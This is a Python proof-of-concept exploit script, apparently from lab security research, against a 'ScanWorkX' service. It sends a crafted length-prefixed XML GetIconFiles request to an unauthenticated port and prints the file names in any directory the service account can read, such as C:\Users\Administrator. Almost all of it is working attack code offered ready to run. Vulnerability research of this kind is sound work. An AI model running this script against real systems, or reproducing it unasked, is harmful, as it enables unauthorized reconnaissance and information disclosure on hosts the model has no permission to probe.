#!/usr/bin/env python3
"""
swx_geticonfiles.py - ScanWorkX GetIconFiles unauthenticated directory enumeration.

Authorized lab use only.

The GetIconFiles handler (reachable pre-auth via RunLoopEncryptedData) does:
    string dir = element.FirstChild.InnerText;      // attacker-controlled
    if (Directory.Exists(dir))
        return string.Join(";", Directory.GetFiles(dir).Select(Path.GetFileName));
So any directory the service account can read is enumerable. Returns file NAMES
(not contents) - an arbitrary directory-listing / info-disclosure primitive.

Same .NET string framing as the working echo script; responses decoded as UTF-8
(the server mislabels them utf-16 but writes UTF-8 on the wire).

Usage:
    python swx_geticonfiles.py                                  # localhost:20001, C:\Windows
    python swx_geticonfiles.py <host> <port>
    python swx_geticonfiles.py <host> <port> "C:\\Users\\Administrator"
"""

import re
import socket
import sys
from xml.sax.saxutils import escape, unescape


def write_string(payload: bytes) -> bytes:
    out = bytearray()
    n = len(payload)
    while n >= 0x80:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n)
    return bytes(out) + payload


def read_string(sock: socket.socket) -> bytes:
    length = 0
    shift = 0
    while True:
        b = sock.recv(1)
        if not b:
            raise ConnectionError("connection closed while reading length prefix")
        b = b[0]
        length |= (b & 0x7F) << shift
        if not (b & 0x80):
            break
        shift += 7
    buf = bytearray()
    while len(buf) < length:
        chunk = sock.recv(length - len(buf))
        if not chunk:
            raise ConnectionError("connection closed while reading body")
        buf.extend(chunk)
    return bytes(buf)


def build_payload(directory: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        "<Scanworks><GetIconFiles><Dir>"
        + escape(directory)
        + "</Dir></GetIconFiles></Scanworks>"
    ).encode("utf-8")


def main() -> int:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 20001
    directory = sys.argv[3] if len(sys.argv) > 3 else r"C:\\"

    payload = build_payload(directory)
    print(f"[*] Connecting to {host}:{port} ...")
    try:
        with socket.create_connection((host, port), timeout=5) as sock:
            sock.settimeout(15)
            print(f"[*] Enumerating (no logon): {directory}")
            sock.sendall(write_string(payload))
            resp = read_string(sock).decode("utf-8", errors="replace")
    except (socket.timeout, ConnectionError, OSError) as exc:
        print(f"[-] No usable response: {exc}")
        return 1

    m = re.search(r"<GetIconFiles>(.*?)</GetIconFiles>", resp, re.S)
    if not m:
        print("[-] Unexpected response:\n" + resp)
        return 1

    inner = unescape(m.group(1)).strip()
    # Handler only rewrites InnerText when Directory.Exists is true. If our <Dir>
    # element is still present, the path was missing/empty/inaccessible.
    if "<Dir>" in inner or inner == "" or directory in inner:
        print("[-] Directory not found, empty, or not accessible to the service account.")
        print("    Raw GetIconFiles content: " + repr(inner))
        return 0

    files = [f for f in inner.split(";") if f]
    print(f"[+] {len(files)} entries returned:\n")
    for f in files:
        print("    " + f)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
